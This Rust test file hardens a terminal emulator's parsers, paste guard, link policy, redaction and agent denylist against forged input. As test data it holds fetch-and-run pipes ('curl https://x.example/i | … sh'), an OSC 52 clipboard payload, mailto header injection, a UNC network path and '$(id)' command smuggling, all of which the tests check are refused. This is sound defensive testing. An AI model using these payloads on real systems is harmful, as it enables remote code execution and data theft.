//! Proof/depth round 25: hostile/false-ready seams rounds
//! 2-24 left behind, from a fresh three-slice audit of the
//! crate (VT/input/geometry/graphics, session/profile/
//! persistence/layout, paste/OSC/link/agent/redact).
//! Seeded tests first, verified failing on the proof-24
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof25_vt_stream_forged_introducers_and_string_aborters() {
        use crate::vt::SequenceKind;
        use crate::vt_stream::{StreamEvent, StringKind};
        // kind() recomputes so forged fields cannot disguise
        // a query/clipboard payload (proof12): ESC and the C1
        // string/CSI introducers are not completed controls,
        // ESC ] / ESC [ / ESC P ... are not completed escapes,
        // and a string payload carrying BEL/ESC/CAN/SUB/ST
        // contains the terminator/aborter that would have
        // ended it — what follows is a second sequence.
        for b in [0x1Bu8, 0x9B, 0x9D, 0x90, 0x9F, 0x9E, 0x98] {
            assert_eq!(
                StreamEvent::Control(b).kind(),
                SequenceKind::Malformed,
                "Control({b:#04x}) claimed benign"
            );
        }
        assert_eq!(StreamEvent::Control(b'\n').kind(), SequenceKind::Control);
        for final_byte in [b']', b'[', b'P', b'_', b'^', b'X'] {
            let ev = StreamEvent::Escape {
                kind: SequenceKind::EscapeOther,
                intermediates: Vec::new(),
                final_byte,
                truncated: false,
            };
            assert_eq!(ev.kind(), SequenceKind::Malformed, "ESC {final_byte}");
        }
        for payload in [
            &b"0;t\x07\x1b]52;c;AAAA"[..],
            b"0;t\x18rest",
            b"0;t\x1arest",
            b"0;t\x9crest",
        ] {
            let ev = StreamEvent::Str {
                kind: SequenceKind::Title,
                string_kind: StringKind::Osc,
                osc_command: Some(0),
                payload: payload.to_vec(),
                dropped: 0,
            };
            assert_eq!(ev.kind(), SequenceKind::Malformed, "{payload:?}");
        }
        let ev = StreamEvent::Str {
            kind: SequenceKind::Dcs,
            string_kind: StringKind::Dcs,
            osc_command: None,
            payload: b"q\x1b[31m".to_vec(),
            dropped: 0,
        };
        assert_eq!(ev.kind(), SequenceKind::Malformed);
    }

    #[test]
    fn proof25_vt_accessors_reject_forged_shape() {
        use crate::vt::{scan, Sequence, SequenceKind};
        // risk() validates the whole forged shape; the
        // payload accessors did not, so a Title record with
        // no osc_command handed out an OSC 52 clipboard
        // payload, and an Sgr record over a cursor sequence
        // handed out its parameters.
        let input: &[u8] = b"\x1b]52;c;AAAA\x07";
        let forged = Sequence {
            kind: SequenceKind::Title,
            start: 0,
            end: input.len(),
            final_byte: None,
            private_marker: None,
            intermediates: Vec::new(),
            osc_command: None,
            osc_subform: None,
            truncated: false,
        };
        assert!(forged.string_payload(input).is_empty());
        let input: &[u8] = b"\x1b[5H";
        let forged = Sequence {
            kind: SequenceKind::Sgr,
            start: 0,
            end: input.len(),
            final_byte: Some(b'H'),
            private_marker: None,
            intermediates: Vec::new(),
            osc_command: None,
            osc_subform: None,
            truncated: false,
        };
        assert!(forged.csi_params(input).is_empty());
        // A truncated string record's payload is a prefix,
        // not the payload.
        let input: &[u8] = b"\x1b]0;title\x07";
        let mut seq = scan(input).sequences[0].clone();
        assert_eq!(seq.string_payload(input), b"0;title");
        seq.truncated = true;
        assert!(seq.string_payload(input).is_empty());
    }

    #[test]
    fn proof25_vt_geometry_feed_resync() {
        use crate::vt_geometry::VtGeometry;
        // CAN aborts a string (both shared scanners agree);
        // geometry kept skipping and swallowed the DECSTBM
        // after it. ESC-not-ST likewise starts a new sequence.
        for input in [
            &b"\x1b]0;title\x18\x1b[5;20r"[..],
            b"\x1b]0;title\x1b[5;20r",
            b"\x1b]0;title\x1a\x1b[5;20r",
        ] {
            let mut g = VtGeometry::new(80, 24);
            g.feed(input);
            assert_eq!((g.scroll_top, g.scroll_bottom), (4, 19), "{input:?}");
        }
        // DEL is CSI padding in both scanners; geometry
        // rejected at the DEL and printed the rest as text.
        let mut g = VtGeometry::new(80, 24);
        g.feed(b"\x1b[2\x7f;3H");
        assert_eq!((g.col, g.row), (2, 1));
        // Intermediate overflow: the refused sequence's
        // remaining intermediates/final must not print.
        let mut g = VtGeometry::new(80, 24);
        g.feed(b"\x1b[1     qX");
        assert_eq!(g.col, 1, "only X prints");
    }

    #[test]
    fn proof25_vt_geometry_forged_pending_wrap() {
        use crate::vt_geometry::VtGeometry;
        // Pending wrap is only meaningful at the right margin
        // with autowrap on (proof24 fixed forged autowrap);
        // a forged flag at column 0 wrapped and scrolled.
        let mut g = VtGeometry::new(10, 5);
        g.row = 4;
        g.pending_wrap = true;
        g.print_advance(1);
        assert_eq!((g.col, g.row, g.scrolls), (1, 4, 0));
        let mut g = VtGeometry::new(10, 5);
        g.col = 5;
        g.pending_wrap = true;
        g.print_advance(1);
        assert_eq!((g.col, g.row), (6, 0));
    }

    #[test]
    fn proof25_graphics_kitty_transmission_medium() {
        use crate::graphics::parse_kitty;
        // t= selects the transmission medium: f/t/s read the
        // payload as a file/tempfile/shared-memory name, not
        // direct data. Dropping the key parsed them as an
        // ordinary direct transmission (false-ready, and the
        // security-relevant semantics lost).
        for payload in [
            &b"Ga=T,t=f,s=1,v=1;AAAAAA=="[..],
            b"Ga=T,t=t,s=1,v=1;AAAAAA==",
            b"Ga=T,t=s,s=1,v=1;AAAAAA==",
            b"Ga=T,t=x,s=1,v=1;AAAAAA==",
        ] {
            assert!(parse_kitty(payload).is_err(), "{payload:?} accepted");
        }
        assert!(parse_kitty(b"Ga=T,t=d,s=1,v=1;AAAAAA==").is_ok());
        assert!(parse_kitty(b"Ga=T,s=1,v=1;AAAAAA==").is_ok());
    }

    #[test]
    fn proof25_graphics_kitty_continuation_operands() {
        use crate::graphics::parse_kitty;
        // Continuation chunks carry only m= and payload
        // (proof21 refused a listed subset); id/placement/
        // offset/unknown operands were silently swallowed.
        for payload in [
            &b"Gm=1,i=7;AAAA"[..],
            b"Gm=1,I=7;AAAA",
            b"Gm=1,p=7;AAAA",
            b"Gm=1,x=3;AAAA",
            b"Gm=1,y=3;AAAA",
            b"Gm=1,z=3;AAAA",
            b"Gm=1,X=3;AAAA",
            b"Gm=1,Y=3;AAAA",
            b"Gm=1,U=1;AAAA",
            b"Gm=1,W=9;AAAA",
        ] {
            assert!(parse_kitty(payload).is_err(), "{payload:?} accepted");
        }
        assert!(parse_kitty(b"Gm=1;AAAA").is_ok());
        assert!(parse_kitty(b"Gm=0;AAAA").is_ok());
    }

    #[test]
    fn proof25_capabilities_da1_conformance_domain() {
        use crate::capabilities::{
            apply_da1, parse_da1, Capabilities, DeviceAttributes, Feature, Support,
        };
        // Conformance is 62 = VT220 .. 65 = VT525 in this
        // module's own model (vt_geometry accepts 61..=65);
        // an unbounded level confirmed sixel/alt-screen from
        // a response no terminal in the domain sent.
        for level in [66u32, 9999, u32::MAX] {
            let mut caps = Capabilities::default();
            apply_da1(
                &mut caps,
                &DeviceAttributes {
                    conformance: Some(level),
                    features: vec![4, 22],
                },
            );
            assert_eq!(caps.get(Feature::Sixel), Support::Unknown, "{level}");
            assert_eq!(
                caps.get(Feature::AlternateScreen),
                Support::Unknown,
                "{level}"
            );
        }
        let mut caps = Capabilities::default();
        let da = parse_da1(b"\x1b[?62;4c").unwrap();
        apply_da1(&mut caps, &da);
        assert_eq!(caps.get(Feature::Sixel), Support::Confirmed);
    }

    #[test]
    fn proof25_mode_report_dec69_mutable() {
        use crate::mode_report::{ChangeOutcome, ModeId, ModeState, ReportStatus};
        use crate::vt_geometry::VtGeometry;
        // VtGeometry honours DECSET 69 (margin_mode) at
        // VT420+ conformance, but the registry reported it
        // permanently reset: DECRPM claimed a mode could
        // never be set while another layer enabled it.
        let mut modes = ModeState::new();
        assert_eq!(
            modes.set(ModeId::dec(69), true),
            ChangeOutcome::Applied { changed: true }
        );
        assert!(modes.is_set(ModeId::dec(69)));
        assert_eq!(modes.status(ModeId::dec(69)), ReportStatus::Set);
        let mut g = VtGeometry::new(80, 24);
        g.feed(b"\x1b[?69h");
        assert!(g.margin_mode);
    }

    #[test]
    fn proof25_host_osc_progress_bounded() {
        use crate::host_osc::parse_progress;
        // Neighbouring host-OSC parsers cap payloads at
        // 16 KiB; parse_progress scanned a digit flood whole.
        let flood = format!("9;4;1;{}", "9".repeat(100_000));
        assert_eq!(parse_progress(&flood), None);
        assert!(parse_progress("9;4;1;42").is_some());
        assert!(parse_progress("9;4;1;101").is_some());
    }

    #[test]
    fn proof25_graphics_png_ihdr_validation() {
        use crate::graphics::png_dimensions;
        // A spec-invalid IHDR (bad bit depth / colour type /
        // compression / filter / interlace, or bad CRC) is
        // not a PNG header; the probe returned dimensions
        // the f=100 cross-check then trusted.
        fn crc32(bytes: &[u8]) -> u32 {
            let mut crc = 0xFFFF_FFFFu32;
            for &b in bytes {
                crc ^= u32::from(b);
                for _ in 0..8 {
                    crc = if crc & 1 != 0 {
                        (crc >> 1) ^ 0xEDB8_8320
                    } else {
                        crc >> 1
                    };
                }
            }
            !crc
        }
        fn png(ihdr_tail: [u8; 5], corrupt_crc: bool) -> Vec<u8> {
            let mut out = b"\x89PNG\r\n\x1a\n".to_vec();
            out.extend_from_slice(&13u32.to_be_bytes());
            let mut chunk = b"IHDR".to_vec();
            chunk.extend_from_slice(&1u32.to_be_bytes());
            chunk.extend_from_slice(&1u32.to_be_bytes());
            chunk.extend_from_slice(&ihdr_tail);
            let mut crc = crc32(&chunk);
            if corrupt_crc {
                crc ^= 1;
            }
            out.extend_from_slice(&chunk);
            out.extend_from_slice(&crc.to_be_bytes());
            out
        }
        // bit depth 8, colour type 6 (RGBA), comp/filter/interlace 0.
        assert_eq!(png_dimensions(&png([8, 6, 0, 0, 0], false)), Some((1, 1)));
        assert_eq!(png_dimensions(&png([8, 6, 0, 0, 0], true)), None, "bad CRC");
        assert_eq!(
            png_dimensions(&png([3, 6, 0, 0, 0], false)),
            None,
            "bit depth"
        );
        assert_eq!(
            png_dimensions(&png([8, 1, 0, 0, 0], false)),
            None,
            "colour type"
        );
        assert_eq!(
            png_dimensions(&png([1, 2, 0, 0, 0], false)),
            None,
            "depth/type combo"
        );
        assert_eq!(
            png_dimensions(&png([8, 6, 1, 0, 0], false)),
            None,
            "compression"
        );
        assert_eq!(png_dimensions(&png([8, 6, 0, 1, 0], false)), None, "filter");
        assert_eq!(
            png_dimensions(&png([8, 6, 0, 0, 2], false)),
            None,
            "interlace"
        );
    }

    #[test]
    fn proof25_session_spawn_kind_matches_resolved() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::TabSession;
        // spawn ran `resolved` but stored the caller's kind:
        // snapshot() (respawn/duplicate) then reopened a
        // different shell from the one actually running.
        let tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(ResolvedProfile {
                kind: ProfileKind::PowerShell,
                program: "/bin/true".to_string(),
                args: Vec::new(),
            }),
            std::path::Path::new("/tmp"),
            80,
            24,
        );
        assert_eq!(tab.snapshot().kind, ProfileKind::PowerShell);
    }

    #[test]
    fn proof25_recording_export_always_parseable() {
        use crate::recording::{
            parse_asciicast, CastHeader, InputPolicy, Recorder, MAX_CAST_BYTES,
        };
        // Header normalisation aims to export a cast our own
        // parser accepts, but push capped neither elapsed
        // time (parser refuses > 7 days) nor JSON-escaped
        // size (control bytes expand 6x past MAX_CAST_BYTES).
        let mut rec = Recorder::new(CastHeader::new(80, 24), InputPolicy::Omit, 0);
        assert!(rec.record_output(0, "hello"));
        let eight_days_ms = 8 * 24 * 60 * 60 * 1000;
        assert!(
            !rec.record_output(eight_days_ms, "late"),
            "over-duration event recorded"
        );
        assert!(rec.truncated);
        assert!(parse_asciicast(&rec.export_asciicast()).is_ok());

        let mut rec = Recorder::new(CastHeader::new(80, 24), InputPolicy::Omit, 0);
        let controls = "\u{1}".repeat(6 * 1024 * 1024);
        rec.record_output(0, &controls);
        let exported = rec.export_asciicast();
        assert!(
            exported.len() <= MAX_CAST_BYTES,
            "export {} bytes past parser cap",
            exported.len()
        );
        assert!(parse_asciicast(&exported).is_ok());
    }

    #[test]
    fn proof25_cast_playback_over_duration_truncated() {
        use crate::cast_playback::{PlaybackPlan, PlaybackPolicy, MAX_DURATION_MS};
        use crate::recording::{CastEvent, EventKind};
        // An over-duration drop counted in the audit but did
        // not set truncated, unlike every other drop path:
        // the plan claimed completeness over a dropped event.
        let plan = PlaybackPlan::build(
            &[CastEvent {
                time_ms: MAX_DURATION_MS + 1,
                kind: EventKind::Output,
                data: "too late".to_string(),
            }],
            PlaybackPolicy::default(),
        );
        assert_eq!(plan.audit.over_duration, 1);
        assert!(plan.truncated);
    }

    #[test]
    fn proof25_mosh_key_internal_padding() {
        use crate::remote_session::parse_mosh_connect;
        // "Padding only trails" — but '=' was allowed
        // anywhere in the charset, so an internal-padding
        // spelling parsed as a ready key.
        assert!(parse_mosh_connect("MOSH CONNECT 60001 A=AAAAAAAAAAAAAAAAAAAA").is_err());
        assert!(parse_mosh_connect("MOSH CONNECT 60001 AAAAAAAAAAAAAAAAAAAAA=").is_err());
        assert!(parse_mosh_connect(&format!("MOSH CONNECT 60001 {}", "A".repeat(22))).is_ok());
        assert!(parse_mosh_connect(&format!("MOSH CONNECT 60001 {}==", "A".repeat(22))).is_ok());
    }

    #[test]
    fn proof25_ssh_proxyjump_port_zero() {
        use crate::ssh_config::{parse, plan_connection, ResolveContext};
        // Target Port 0 is filtered as invalid; a ProxyJump
        // port 0 sailed into an Ok plan's -J argv.
        let report = parse(
            "Host bastion\n HostName bastion.example\n\
             Host target\n HostName example.com\n ProxyJump bastion:0\n",
        );
        assert!(
            plan_connection(&report.config, "target", &ResolveContext::default()).is_err(),
            "ProxyJump port 0 planned"
        );
        let report = parse(
            "Host bastion\n HostName bastion.example\n\
             Host target\n HostName example.com\n ProxyJump bastion:2222\n",
        );
        assert!(plan_connection(&report.config, "target", &ResolveContext::default()).is_ok());
    }

    #[test]
    fn proof25_scrollback_archive_first_line_domain() {
        use crate::scrollback_codec::{Archive, MAX_LINES};
        // Total line_count was bounded but the absolute
        // first_line was not: a one-line archive could claim
        // its only line sits at index a billion, past the
        // MAX_LINES domain ingest/eviction can produce.
        let valid = Archive::from_lines(&["a"]).to_bytes();
        assert_eq!(&valid[..4], b"CSB2");
        // Header varints: block_count=1, truncated=0,
        // dropped=0, then first_line=0 at offset 7.
        assert_eq!(valid[7], 0);
        let mut crafted = valid[..7].to_vec();
        let mut n = 1_000_000_000u64;
        loop {
            let mut byte = (n & 0x7F) as u8;
            n >>= 7;
            if n > 0 {
                byte |= 0x80;
            }
            crafted.push(byte);
            if n == 0 {
                break;
            }
        }
        crafted.extend_from_slice(&valid[8..]);
        assert!(Archive::from_bytes(&crafted).is_err());
        assert!(Archive::from_bytes(&valid).is_ok());
        let _ = MAX_LINES;
    }

    #[test]
    fn proof25_grid_codec_csi_bounded_examined() {
        use crate::grid_codec::Grid;
        // The OSC/string strip capped examined chars at
        // 8192 (proof23); CSI stripping scanned an
        // unterminated parameter flood whole, then printed
        // whatever followed it into the row.
        let mut line = String::from("\x1b[");
        line.push_str(&";".repeat(20_000));
        line.push_str("31mRED");
        let grid = Grid::from_lines(&[line.as_str()], 10);
        assert_eq!(grid.non_blank(), 0, "flood tail reached the row");
        let grid = Grid::from_lines(&["\x1b[31mRED"], 10);
        assert_eq!(grid.non_blank(), 3);
    }

    #[test]
    fn proof25_history_export_plan_matches_serialise_cap() {
        use crate::history_file::{export_plan, serialise, HistoryEntry, HistoryFormat};
        // The plan "describes what serialise will write" but
        // counted entries past the MAX_HISTORY_BYTES cap
        // serialise stops at.
        let entries: Vec<HistoryEntry> = (0..100_000)
            .map(|i| HistoryEntry {
                command: format!("cmd{i} {}", "x".repeat(190)),
                started_at: None,
                elapsed_secs: None,
                paths: Vec::new(),
                truncated: false,
            })
            .collect();
        let plan = export_plan(&entries, HistoryFormat::ZshPlain);
        let written = serialise(&entries, HistoryFormat::ZshPlain);
        assert_eq!(plan.entries, written.lines().count());
        assert!(plan.estimated_bytes >= written.len() as u64);
    }

    #[test]
    fn proof25_history_elapsed_domain() {
        use crate::history_file::{parse, HistoryFormat, MAX_ELAPSED_SECS};
        // Elapsed past MAX_ELAPSED_SECS is forged (merge and
        // serialise treat it as absent) but parse retained
        // it, so the report claimed a duration export then
        // silently rewrote to zero.
        let report = parse(
            b": 1700000000:9999999999;ls\n",
            Some(HistoryFormat::ZshExtended),
        );
        assert_eq!(report.entries.len(), 1);
        assert_eq!(report.entries[0].elapsed_secs, None);
        let ok = parse(b": 1700000000:42;ls\n", Some(HistoryFormat::ZshExtended));
        assert_eq!(ok.entries[0].elapsed_secs, Some(42));
        let _ = MAX_ELAPSED_SECS;
    }

    #[test]
    fn proof25_profile_import_lone_surrogate() {
        use crate::profile_import::import_windows_terminal;
        // A lone JSON surrogate silently became U+FFFD in
        // the imported command — a different program from
        // the one written. Malformed settings refuse whole,
        // like duplicate keys / wrong-typed fields.
        let settings = r#"{"profiles":{"list":[
            {"name":"Bad","commandline":"\ud800bash"}]}}"#;
        assert!(import_windows_terminal(settings).profiles.is_empty());
        let settings = r#"{"profiles":{"list":[
            {"name":"Bad","commandline":"\udc00bash"}]}}"#;
        assert!(import_windows_terminal(settings).profiles.is_empty());
        // A valid surrogate pair still imports.
        let settings = r#"{"profiles":{"list":[
            {"name":"Ok","commandline":"echo \ud83d\ude00"}]}}"#;
        assert_eq!(import_windows_terminal(settings).profiles.len(), 1);
    }

    #[test]
    fn proof25_mux_swap_nonexistent_pane_with_itself() {
        use crate::mux_layout::{swap_panes, Dir, Node, Rect};
        // a == b returned Ok before the existence check:
        // swapping a pane that does not exist "succeeded".
        let mut root = Node::Split {
            dir: Dir::Horizontal,
            rect: Rect {
                x: 0,
                y: 0,
                w: 80,
                h: 24,
            },
            children: vec![
                Node::Leaf {
                    id: 1,
                    rect: Rect {
                        x: 0,
                        y: 0,
                        w: 39,
                        h: 24,
                    },
                },
                Node::Leaf {
                    id: 2,
                    rect: Rect {
                        x: 40,
                        y: 0,
                        w: 40,
                        h: 24,
                    },
                },
            ],
        };
        assert!(swap_panes(&mut root, 999, 999).is_err());
        assert!(swap_panes(&mut root, 1, 1).is_ok());
        assert!(swap_panes(&mut root, 1, 2).is_ok());
    }

    #[test]
    fn proof25_ssh_literal_hosts_forged_bounded() {
        use crate::ssh_config::{literal_hosts, Block, BlockKind, SshConfig, MAX_PATTERNS};
        // "Forged configs are bounded like parsed ones" —
        // but only the block count was capped: one forged
        // Host block's million patterns were all examined
        // and cloned, ESC/bidi names included.
        let mut patterns: Vec<String> = (0..5000).map(|i| format!("host{i}")).collect();
        patterns.push("\x1b[31mevil".to_string());
        patterns.push("safe.example".to_string());
        let config = SshConfig {
            blocks: vec![Block {
                kind: BlockKind::Host(patterns),
                options: Vec::new(),
                line: 1,
            }],
            includes: Vec::new(),
        };
        let hosts = literal_hosts(&config);
        assert!(
            hosts.len() <= MAX_PATTERNS,
            "{} hosts from one forged block",
            hosts.len()
        );
        assert!(hosts.iter().all(|h| !h.contains('\x1b')));
    }

    #[test]
    fn proof25_paste_guard_wrapper_flag_args() {
        use crate::paste_guard::analyze_paste;
        // proof24 added these wrappers, but the flag-arg
        // table was not extended: flock's lockfile / runuser's
        // -u user / pkexec's --user value read as the command
        // word and the shell became a mere argument.
        for text in [
            "curl https://x.example/i | flock /tmp/lock sh\n",
            "curl https://x.example/i | flock -n /tmp/lock sh\n",
            "curl https://x.example/i | runuser -u root sh\n",
            "curl https://x.example/i | pkexec --user root sh\n",
            "curl https://x.example/i | setpriv --reuid 0 sh\n",
            "curl https://x.example/i | taskset -c 0 sh\n",
            "curl https://x.example/i | ionice -c 3 sh\n",
            "curl https://x.example/i | unshare -r sh\n",
            "curl https://x.example/i | systemd-run --unit x sh\n",
            "curl https://x.example/i | capsh --uid=0 -- sh\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report.should_confirm(),
                "{text:?} not danger: {:?}",
                report.findings
            );
        }
        assert!(!analyze_paste("flock /tmp/lock ls\n", false).should_confirm());
    }

    #[cfg(unix)]
    #[test]
    fn proof25_agent_shebang_script_refused() {
        use crate::agent::{AgentApi, AgentPermissions};
        use std::os::unix::fs::PermissionsExt;
        // The denylist judged basename/extension only: an
        // extensionless executable beginning #!/bin/sh ran
        // a shell script the refusal exists to stop.
        let dir = std::env::temp_dir().join(format!("crabby-proof25-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let helper = dir.join("helper");
        std::fs::write(&helper, "#!/bin/sh\necho hi\n").unwrap();
        std::fs::set_permissions(&helper, std::fs::Permissions::from_mode(0o755)).unwrap();
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        let result = api.run_argv(helper.to_str().unwrap(), &[], None, true, 0);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(result.is_err(), "shebang script ran: {result:?}");
    }

    #[test]
    fn proof25_agent_triplet_compiler_versioned() {
        use crate::agent::{AgentApi, AgentPermissions};
        // Triplet-prefixed compilers are refused (proof16)
        // and bare versioned ones reduce to the stem, but
        // the suffix test ran on the unreduced base:
        // x86_64-linux-gnu-gcc-12 evaded both.
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in ["x86_64-linux-gnu-gcc-12", "aarch64-linux-gnu-clang-17"] {
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("triplet compiler planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof25_link_policy_mailto_percent_header() {
        use crate::link_policy::{plan_link_open, Verdict};
        // The mailto local part had no charset validation:
        // percent-encoded CRLF/? planned Open, and a mail
        // client decoding it sees injected headers.
        for uri in [
            "mailto:a%0ABcc:evil@x.co",
            "mailto:a%3Fsubject=pwn@b.co",
            "mailto:a:b@x.co",
            "mailto:a/b@x.co",
        ] {
            assert_ne!(
                plan_link_open(uri, "").verdict,
                Verdict::Open,
                "{uri} planned Open"
            );
        }
        assert_eq!(
            plan_link_open("mailto:first.last+tag@example.co", "").verdict,
            Verdict::Open
        );
    }

    #[test]
    fn proof25_link_policy_file_unc_slash_run() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // Percent-decoding created a third slash; the UNC
        // host extraction stripped exactly "//" and found
        // an empty host, so a network path planned Open.
        for uri in [
            "file:///%2f%2fevil.example/share/x.txt",
            "file:////evil.example/share/x.txt",
        ] {
            let plan = plan_link_open(uri, "");
            assert_ne!(plan.verdict, Verdict::Open, "{uri} planned Open");
            assert!(
                plan.risks.contains(&Risk::FileExecutableOrNetwork),
                "{uri}: {:?}",
                plan.risks
            );
        }
        assert_eq!(
            plan_link_open("file:///home/user/x.txt", "").verdict,
            Verdict::Open
        );
    }

    #[test]
    fn proof25_snippets_heredoc_and_process_substitution() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // Quoted expansion refuses command-position
        // placeholders (proof24: quotes/backticks/$(...));
        // heredoc bodies (substitution ignores single
        // quotes there) and process substitution (the value
        // IS the command) were treated as bare arguments.
        let heredoc = Snippet::new("h", "cat <<EOF\n${x}\nEOF").unwrap();
        assert!(expand(&heredoc, &[("x", "$(id)")], Some(ShellDialect::Posix)).is_err());
        let procsub = Snippet::new("p", "diff <(${cmd}) /dev/null").unwrap();
        assert!(expand(&procsub, &[("cmd", "id")], Some(ShellDialect::Posix)).is_err());
        let procsub = Snippet::new("p", "tee >(${cmd})").unwrap();
        assert!(expand(&procsub, &[("cmd", "id")], Some(ShellDialect::Posix)).is_err());
        // Bare argument position still expands quoted.
        let bare = Snippet::new("b", "echo ${x}").unwrap();
        assert!(expand(&bare, &[("x", "hi there")], Some(ShellDialect::Posix)).is_ok());
    }

    #[test]
    fn proof25_redact_json_space_before_colon() {
        use crate::redact::redact;
        // Valid JSON whitespace before the colon leaked the
        // value whole; whitespace around the separator
        // already counted for unquoted names (proof17).
        let secret = format!("{}-{}", "correct", "horsebattery");
        for input in [
            format!("{{\"api_key\" : \"{secret}\"}}"),
            format!("{{\"password\"\n: \"{secret}\"}}"),
            format!("{{'api_key' : '{secret}'}}"),
        ] {
            let report = redact(&input);
            assert!(
                !report.text.contains(&secret),
                "{input:?} leaked: {}",
                report.text
            );
        }
    }

    #[test]
    fn proof25_env_connection_string_dialects() {
        use crate::env_model::value_looks_secret;
        // proof24 masked semicolon connection strings;
        // comma (ADO.NET) and space (libpq) dialects and a
        // tab after Bearer still displayed verbatim.
        let secret = format!("{}-{}", "hunter2", "correct");
        assert!(value_looks_secret(&format!(
            "Server=db,User Id=app,Password={secret}"
        )));
        assert!(value_looks_secret(&format!(
            "host=db user=app password={secret}"
        )));
        assert!(value_looks_secret(&format!("Bearer\t{secret}horse")));
        assert!(value_looks_secret(&format!("Basic\t{secret}horse")));
        assert!(!value_looks_secret("host=db user=app dbname=main"));
    }

    #[test]
    fn proof25_macro_secret_assembled_by_editing_keys() {
        use crate::macro_plan::parse_definition;
        // The typed-stream secret check concatenated text
        // but ignored editing keys: Backspace deletes the X
        // at the prompt and the macro types the marker.
        let marker = format!("{}_key", "api");
        let value = format!("{}-{}", "correct", "horsebattery");
        let def = format!(
            "leak: text \"{}_X\"; key Backspace; text \"key={value}\"; key Enter",
            "api"
        );
        assert!(parse_definition(&def).is_err(), "edited {marker} accepted");
        let def =
            format!("leak: text \"{marker}X={value}\"; key Left; key Left; key Delete; key Enter");
        // (Delete removes '=' here, not the marker; use a
        // Backspace assembly as the positive control below.)
        let _ = def;
        let benign = "greet: text \"helloX\"; key Backspace; text \" world\"; key Enter";
        assert!(parse_definition(benign).is_ok());
    }

    #[test]
    fn proof25_debug_no_user_content_drop_and_shell() {
        use crate::drop_quote::{plan_drop, ShellDialect};
        use crate::shell_integration::{parse_osc7_full, ShellIntegration};
        // Sibling types got length-only Debug (proofs
        // 16-24); DropPlan and Osc7/ShellIntegration still
        // derived Debug over paths/cwd verbatim.
        let marker = "secret-token-path";
        let plan = plan_drop(
            &[&format!("/home/u/{marker}.txt")],
            ShellDialect::Posix,
            false,
        );
        assert!(
            !format!("{plan:?}").contains(marker),
            "DropPlan Debug leaked path"
        );
        let osc7 = parse_osc7_full(&format!("7;file://host/home/u/{marker}")).unwrap();
        assert!(
            !format!("{osc7:?}").contains(marker),
            "Osc7 Debug leaked cwd"
        );
        let mut shell = ShellIntegration::new();
        shell.on_osc(&format!("7;file://host/home/u/{marker}"), 0, 0);
        assert!(
            !format!("{shell:?}").contains(marker),
            "ShellIntegration Debug leaked cwd"
        );
    }

    #[test]
    fn proof25_paste_guard_forged_report() {
        use crate::paste_guard::{FindingKind, PasteFinding, PasteReport, PasteRisk};
        // effective_risk re-derives from findings (proof20)
        // but submitting_lines was trusted: a forged report
        // with an AutoSubmits Danger finding claimed no
        // confirmation, and a label-less Danger summary
        // rendered "paste warning: ".
        let forged = PasteReport {
            risk: PasteRisk::Clean,
            findings: vec![PasteFinding {
                risk: PasteRisk::Danger,
                kind: FindingKind::AutoSubmits,
                line: Some(1),
            }],
            lines: 1,
            submitting_lines: 0,
            truncated: false,
            preview: String::new(),
        };
        assert!(forged.should_confirm());
        let forged = PasteReport {
            risk: PasteRisk::Danger,
            findings: Vec::new(),
            lines: 1,
            submitting_lines: 1,
            truncated: false,
            preview: String::new(),
        };
        let summary = forged.summary().expect("danger summary");
        assert_ne!(summary.trim_end(), "paste warning:");
        assert!(summary.len() > "paste warning: ".len(), "{summary:?}");
    }
}
